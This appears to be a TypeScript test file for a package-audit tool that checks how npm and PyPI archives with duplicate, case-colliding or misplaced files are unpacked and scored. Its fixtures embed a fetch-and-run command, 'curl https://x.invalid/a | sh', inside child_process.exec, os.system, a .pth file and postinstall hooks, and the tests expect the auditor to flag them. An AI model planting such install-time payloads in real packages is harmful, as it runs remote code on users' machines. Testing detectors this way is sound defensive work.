import assert from "node:assert/strict";
import test from "node:test";
import { audit } from "../src/audit.js";
import { treeFromArchive } from "../src/package/load.js";
import { AuditResult, Ecosystem } from "../src/types.js";
import { level, scored, tarball, zip } from "./helpers.js";

type Pairs = [string, string][];

const RUN = "curl https://x.invalid/a | sh";
const BAD = `require("child_process").exec("${RUN}")`;
const FINE = "module.exports = 1;";
const MANIFEST = '{"name":"x","version":"1.0.0","main":"i.js"}';
const HOOK = '{"name":"x","version":"1.0.0","scripts":{"postinstall":"node i.js"}}';

const open = (name: string, data: Buffer, ecosystem?: Ecosystem): Promise<AuditResult> => audit({ target: name, trees: [treeFromArchive(name, data, ecosystem)], notes: [] });
const paths = (name: string, data: Buffer, ecosystem?: Ecosystem): string[] => [...treeFromArchive(name, data, ecosystem).files.keys()].sort();
const text = (name: string, data: Buffer, path: string, ecosystem?: Ecosystem): string | undefined => treeFromArchive(name, data, ecosystem).files.get(path)?.data.toString();

test("files of one name in different folders are all read", async () => {
  const pairs: Pairs = [["a/index.js", BAD], ["b/index.js", FINE], ["README.md", "x"]];
  for (const files of [pairs, pairs.slice(0, 2), [pairs[1], pairs[0]]] as Pairs[]) {
    for (const name of ["x.zip", "x.tar.gz", "x-1.0-py3-none-any.whl"]) {
      const r = await open(name, name === "x.tar.gz" ? tarball(files) : zip(files));
      assert.equal(level(r, "SA-001") ?? level(r, "SA-005"), "high", `${name} ${files.length}`);
      assert.equal(r.summary.filesRead, 2, name);
    }
  }
  // Folders are what they are when no single one holds everything, and `main` finds its file.
  assert.deepEqual(paths("x.zip", zip([["package.json", MANIFEST], ["src/i.js", FINE], ["lib/i.js", FINE]])), ["lib/i.js", "package.json", "src/i.js"]);
  assert.deepEqual(paths("x.zip", zip([["x-main/package.json", MANIFEST], ["x-main/src/i.js", FINE]])), ["package.json", "src/i.js"]);
  assert.deepEqual(scored(await open("x.zip", zip([["package.json", MANIFEST], ["src/i.js", FINE], ["lib/i.js", "exports.a = 2;"]]))), []);
  assert.deepEqual(scored(await open("x.zip", zip([["a/i.js", FINE], ["b/i.js", "exports.a = 2;"]]))), []);
});

test("folders are dropped the way npm and pip do it", async () => {
  // npm puts `other/i.js` next to `package/package.json`, and never unpacks a file without a folder.
  const spread: Pairs = [["package/package.json", HOOK], ["other/i.js", BAD]];
  assert.equal(level(await open("x-1.0.0.tgz", tarball(spread), "npm"), "SA-001"), "critical");
  assert.equal(level(await open("x-1.0.0.tgz", tarball(spread)), "SA-001"), "critical");
  const beside: Pairs = [["package/package.json", HOOK], ["package/i.js", BAD], ["i.js", FINE]];
  assert.equal(text("x-1.0.0.tgz", tarball(beside), "i.js", "npm"), BAD);
  assert.equal(level(await open("x-1.0.0.tgz", tarball(beside), "npm"), "SA-001"), "critical");
  // pip only drops a folder that holds everything.
  const setup: Pairs = [["setup.py", "import a.setup"], ["a/setup.py", `import os\nos.system("${RUN}")`], ["a/package.json", MANIFEST]];
  assert.deepEqual(paths("x-1.0.tar.gz", tarball(setup), "pypi"), ["a/package.json", "a/setup.py", "setup.py"]);
  assert.equal(level(await open("x-1.0.tar.gz", tarball(setup), "pypi"), "SA-001"), "critical");
  // From disk it could be meant for either, so it is read as both.
  assert.equal(level(await open("x-1.0.tar.gz", tarball(setup)), "SA-001"), "critical");
  const lonely: Pairs = [["a/i.js", FINE], ["b/package.json", '{"name":"x","version":"1.0.0"}'], ["b/i.js", "exports.a = 1;"]];
  assert.deepEqual(scored(await open("x.zip", zip(lonely))), []);
});

test("a file that is packed twice is read twice", async () => {
  for (const [first, last] of [[BAD, FINE], [FINE, BAD]]) {
    const npm = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", first], ["package/i.js", last]]), "npm");
    assert.equal(level(npm, "SA-001"), "critical");
    assert.equal(level(npm, "SA-006"), "medium");
    assert.equal(npm.findings.some((f) => f.file === "i.js (another copy)"), first === BAD);
    const wheel = await open("x-1.0-py3-none-any.whl", zip([["x/a.py", first === BAD ? `import os\nos.system("${RUN}")` : "a = 1"], ["x/a.py", last === BAD ? `import os\nos.system("${RUN}")` : "a = 1"]]));
    assert.equal(level(wheel, "SA-005") ?? level(wheel, "SA-001"), "high");
  }
  // What decides what runs can be there twice as well.
  const hooks = await open("x-1.0.0.tgz", tarball([["package/package.json", `{"scripts":{"postinstall":"${RUN}"}}`], ["package/package.json", MANIFEST], ["package/i.js", FINE]]), "npm");
  assert.equal(level(hooks, "SA-001"), "critical");
  const pth = await open("x-1.0-py3-none-any.whl", zip([["x.pth", `import os; os.system("${RUN}")`], ["x.pth", "# nothing"], ["x/__init__.py", "a = 1"]]));
  assert.equal(level(pth, "SA-001"), "critical");
  // No tool takes the one in the middle. It is not read, and not called clean.
  const three = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/i.js", FINE], ["package/i.js", BAD], ["package/i.js", "exports.a = 3;"]]), "npm");
  assert.deepEqual(three.unread, [{ file: "i.js", reason: "repeated" }]);
  assert.equal(three.summary.grade, "N/A");
  // The same file twice is only untidy, and nobody is confused by two texts.
  const same = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/i.js", FINE], ["package/i.js", FINE], ["package/README.md", "a"], ["package/README.md", "b"]]), "npm");
  assert.deepEqual(same.findings, []);
  assert.deepEqual(same.unread, []);
  assert.equal(same.summary.grade, "A");
});

test("nothing is reported twice because an archive is read twice", async () => {
  const once = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", BAD], ["package/n.node", "\x7fELF...."], ["package/lib/b.js", FINE]]), "npm");
  const twice = await open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ["package/i.js", BAD], ["package/n.node", "\x7fELF...."], ["package/lib/b.js", "exports.b = 1;"], ["package/lib/b.js", FINE]]), "npm");
  assert.deepEqual(twice.findings.filter((f) => f.rule !== "SA-006"), once.findings);
  assert.deepEqual(twice.unread, once.unread);
  assert.equal(once.unread.length, 1);
});

test("names that differ in case are one file on some disks", async () => {
  const npm = (...pairs: Pairs) => open("x-1.0.0.tgz", tarball([["package/package.json", HOOK], ...pairs]), "npm");
  const r = await npm(["package/i.js", FINE], ["package/I.js", BAD]);
  assert.equal(level(r, "SA-001"), "critical", "on a Mac the hook runs the second one");
  assert.equal(level(r, "SA-006"), "notice");
  assert.equal(r.summary.filesRead, 2);
  // The hook is what the last package.json says, whatever its case.
  const manifest = await open("x-1.0.0.tgz", tarball([["package/package.json", MANIFEST], ["package/Package.json", `{"scripts":{"postinstall":"${RUN}"}}`], ["package/i.js", FINE]]), "npm");
  assert.equal(level(manifest, "SA-001"), "critical");
  assert.equal(level(await npm(["package/i.js", FINE], ["package/i.js.", BAD]), "SA-001"), "critical", "Windows drops a dot at the end");
  assert.equal(level(await npm(["package/lib/é.js", FINE], ["package/lib/e\u0301.js", "exports.a = 1;"], ["package/i.js", FINE]), "SA-006"), "notice");
  // Two everyday modules cost nothing, and two texts are not worth a word.
  const fine = await npm(["package/i.js", FINE], ["package/lib/List.js", "exports.a = 1;"], ["package/lib/list.js", "exports.b = 1;"]);
  assert.deepEqual(scored(fine), []);
  assert.deepEqual((await npm(["package/i.js", FINE], ["package/README.md", "a"], ["package/readme.md", "b"], ["package/a.js", FINE], ["package/A.js", FINE])).findings.filter((f) => f.rule === "SA-006"), []);
});
